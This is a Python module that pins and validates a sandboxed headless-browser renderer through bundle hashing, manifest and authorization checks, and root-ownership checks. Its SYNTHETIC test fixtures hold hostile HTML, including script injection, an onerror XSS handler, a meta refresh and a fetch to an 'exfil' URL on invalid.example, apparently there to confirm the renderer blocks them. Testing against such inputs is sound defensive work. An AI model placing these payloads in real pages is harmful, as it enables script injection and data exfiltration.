"""Pinned renderer inventory and exact-source authorization gates."""
import hashlib
import importlib.metadata
import json
import os
from pathlib import Path
import datetime
import re
import stat
import subprocess

PLAYWRIGHT = "1.62.0"
LXML = "6.1.1"
REVISION = "1234"
BROWSER = "151.0.7922.34"
SOURCE_AUTHORIZATION_SCHEMA = "dealspec-render-source-authorization-0.1"
SYNTHETIC = {
    "visibility": """<html><body><p>Visible 2</p><p style="display:none">except 9</p><p style="color:white">hidden color 8</p><table><tr><td>Holder</td><td>100</td></tr></table><script>document.body.innerHTML='PWNED'</script></body></html>""",
    "layout": """<html><body><p>Ordinary terms <sup>1</sup></p><p style="opacity:0">Hidden opacity</p><div style="height:0;overflow:hidden"><p>Clipped clause</p></div><p style="position:absolute;left:5000px">Offscreen clause</p><p>1. Footnote</p><img src="https://invalid.example/resource"><script>document.write('SCRIPT_RAN')</script></body></html>""",
    "hostile_structure": (
        "<!doctype html><html><head><meta http-equiv='refresh' content='0;url=https://invalid.example/refresh'>"
        "<style>.nested{contain:layout;position:relative}td{white-space:nowrap}</style></head><body>"
        "<form action='https://invalid.example/submit'><input type='hidden' value='synthetic'>"
        "<iframe src='https://invalid.example/frame'></iframe>"
        "<img src='https://invalid.example/pixel.png' onerror=\"document.body.innerText='SCRIPT_RAN'\">"
        "<table><thead><tr><th>Investor<th>Class<th>Shares<th>Price</thead><tbody>"
        + "".join(f"<tr><td>Holder {i}<td>Series A<td>{i+1}<td>2.50" for i in range(512))
        + "</tbody></table><div class='nested'>"*64+"deep synthetic node"+"</div>"*64
        + "<script>document.body.innerText='SCRIPT_RAN';fetch('https://invalid.example/exfil')</script>"
        + "</form></body></html>"
    ),
}

def digest(path):
    with path.open("rb") as f:
        return hashlib.file_digest(f, "sha256").hexdigest()

def inventory(bundle):
    """Inventory all regular bundle files and system font files; reject symlinks."""
    if importlib.metadata.version("playwright") != PLAYWRIGHT or importlib.metadata.version("lxml") != LXML:
        raise RuntimeError("renderer dependency version mismatch")
    bundle = Path(bundle)
    if bundle.is_symlink() or not bundle.is_dir():
        raise RuntimeError("invalid renderer bundle")
    files = {}
    for p in sorted(bundle.rglob("*")):
        if p.is_symlink() or not (p.is_dir() or p.is_file()):
            raise RuntimeError("nonregular browser bundle entry")
        if p.is_file():
            files[str(p.relative_to(bundle))] = digest(p)
    shell = [name for name in files if name.startswith("chromium_headless_shell-"+REVISION+"/")
             and Path(name).name in {"chrome-headless-shell", "headless_shell"}]
    if len(shell) != 1 or not os.access(bundle/shell[0], os.X_OK):
        raise RuntimeError("pinned headless executable missing")
    fonts = subprocess.run(["fc-list", "--format", "%{file}\\n"], check=True,
                           capture_output=True, text=True, timeout=10).stdout.splitlines()
    if not fonts:
        raise RuntimeError("no installed fonts")
    return {"playwright": PLAYWRIGHT, "lxml": LXML, "revision": REVISION,
            "browser_version": BROWSER, "executable": shell[0], "files": files,
            "fonts": {p: digest(Path(p)) for p in sorted(set(fonts))},
            "viewport": [[1280, 1000], [800, 1000]], "device_scale_factor": 1}

def validate_inventory(bundle):
    # The operator must independently obtain/review the manifest and pin its digest.
    # The launcher cannot authenticate a compromised host or a caller controlling env.
    path = os.environ.get("DEALSPEC_RENDER_MANIFEST")
    expected = os.environ.get("DEALSPEC_RENDER_MANIFEST_SHA256")
    if not path or not expected:
        raise RuntimeError("reviewed deployment manifest required")
    with Path(path).open("rb") as f:
        raw = f.read(4_000_001)
    if len(raw) > 4_000_000 or hashlib.sha256(raw).hexdigest() != expected:
        raise RuntimeError("deployment manifest digest mismatch")
    if json.loads(raw) != inventory(bundle):
        raise RuntimeError("deployment inventory mismatch")
    return expected

def validate_source_authorization(source_sha256):
    """Validate one source against operator-pinned authorization and runtime identities."""
    if not isinstance(source_sha256, str) or not re.fullmatch(r"[0-9a-f]{64}", source_sha256):
        raise RuntimeError("invalid source digest for authorization")
    path_value = os.environ.get("DEALSPEC_RENDER_AUTHORIZATION")
    expected = os.environ.get("DEALSPEC_RENDER_AUTHORIZATION_SHA256")
    if not path_value or not expected or not re.fullmatch(r"[0-9a-f]{64}", expected):
        raise RuntimeError("pinned source authorization required")
    path = Path(path_value)
    if not path.is_absolute() or path.is_symlink():
        raise RuntimeError("invalid source authorization path")
    try:
        fd = os.open(path, os.O_RDONLY | getattr(os, "O_NOFOLLOW", 0))
    except OSError as exc:
        raise RuntimeError("source authorization file unavailable") from exc
    with os.fdopen(fd, "rb") as auth_file:
        info = os.fstat(auth_file.fileno())
        if not stat.S_ISREG(info.st_mode) or info.st_mode & (stat.S_IWGRP | stat.S_IWOTH):
            raise RuntimeError("source authorization must be regular and not group/world writable")
        raw = auth_file.read(256_001)
    if len(raw) > 256_000 or hashlib.sha256(raw).hexdigest() != expected:
        raise RuntimeError("source authorization digest mismatch")
    try:
        record = json.loads(raw)
    except (ValueError, UnicodeDecodeError) as exc:
        raise RuntimeError("invalid source authorization record") from exc
    fields = {"schema", "authorization_id", "scope", "expires_at", "source_sha256",
              "renderer_candidate_commit", "qualification_evidence_sha256", "runtime_manifest_sha256"}
    if not isinstance(record, dict) or set(record) != fields:
        raise RuntimeError("invalid source authorization fields")
    if record["schema"] != SOURCE_AUTHORIZATION_SCHEMA:
        raise RuntimeError("unsupported source authorization schema")
    if (not isinstance(record["authorization_id"], str)
            or not re.fullmatch(r"[A-Za-z0-9._:-]{1,100}", record["authorization_id"])):
        raise RuntimeError("invalid source authorization identity")
    if not isinstance(record["scope"], str) or record["scope"] not in {"synthetic", "authentic_pilot"}:
        raise RuntimeError("invalid source authorization scope")
    if (not isinstance(record["source_sha256"], list) or not record["source_sha256"]
            or len(record["source_sha256"]) > 10
            or any(not isinstance(x, str) or not re.fullmatch(r"[0-9a-f]{64}", x)
                   for x in record["source_sha256"])
            or len(set(record["source_sha256"])) != len(record["source_sha256"])):
        raise RuntimeError("invalid authorized source digest list")
    try:
        expires = datetime.datetime.fromisoformat(record["expires_at"].replace("Z", "+00:00"))
    except (TypeError, ValueError, AttributeError) as exc:
        raise RuntimeError("invalid authorization expiry") from exc
    if expires.tzinfo is None or expires <= datetime.datetime.now(datetime.timezone.utc):
        raise RuntimeError("source authorization expired or timezone missing")
    if source_sha256 not in record["source_sha256"]:
        raise RuntimeError("source digest not authorized")
    expected_commit = os.environ.get("DEALSPEC_RENDER_CANDIDATE_COMMIT")
    expected_evidence = os.environ.get("DEALSPEC_RENDER_QUALIFICATION_EVIDENCE_SHA256")
    expected_runtime = os.environ.get("DEALSPEC_RENDER_MANIFEST_SHA256")
    if (not expected_commit or not re.fullmatch(r"[0-9a-f]{40}", expected_commit)
            or not expected_evidence or not re.fullmatch(r"[0-9a-f]{64}", expected_evidence)
            or not expected_runtime or not re.fullmatch(r"[0-9a-f]{64}", expected_runtime)
            or record["renderer_candidate_commit"] != expected_commit
            or record["qualification_evidence_sha256"] != expected_evidence
            or record["runtime_manifest_sha256"] != expected_runtime):
        raise RuntimeError("authorized renderer qualification or runtime identity mismatch")
    return {"path": path.resolve(), "sha256": expected,
            "authorization_id": record["authorization_id"], "scope": record["scope"],
            "renderer_candidate_commit": record["renderer_candidate_commit"],
            "qualification_evidence_sha256": record["qualification_evidence_sha256"],
            "runtime_manifest_sha256": record["runtime_manifest_sha256"]}

def validate_qualification_ownership(bundle, launcher):
    """Require protected root-owned artifacts for the strict qualification path."""
    path=Path(launcher)
    if not path.is_absolute() or path.is_symlink():
        raise RuntimeError("dedicated root-owned Bubblewrap launcher required")
    st=path.stat()
    if (not stat.S_ISREG(st.st_mode) or st.st_uid!=0 or st.st_gid!=os.getgid()
        or stat.S_IMODE(st.st_mode)!=0o750):
        raise RuntimeError("Bubblewrap launcher ownership or mode mismatch")
    bundle=Path(bundle)
    if bundle.is_symlink() or not bundle.is_dir():
        raise RuntimeError("invalid protected browser bundle")
    for item in (bundle,*bundle.rglob("*")):
        if item.is_symlink():
            raise RuntimeError("symlink in protected browser bundle")
        mode=item.lstat().st_mode
        expected=0o750 if item.is_dir() or (item.is_file() and os.access(item,os.X_OK)) else 0o640
        st=item.stat()
        if (st.st_uid!=0 or st.st_gid!=os.getgid() or stat.S_IMODE(mode)!=expected
            or (mode & 0o022)):
            raise RuntimeError("browser bundle ownership or mode mismatch")
    launcher_st=path.stat()
    return {"launcher":{"uid":launcher_st.st_uid,"gid":launcher_st.st_gid,
                        "mode":format(stat.S_IMODE(launcher_st.st_mode),"04o")},
            "browser_bundle":"root-owned and service-group read-only"}
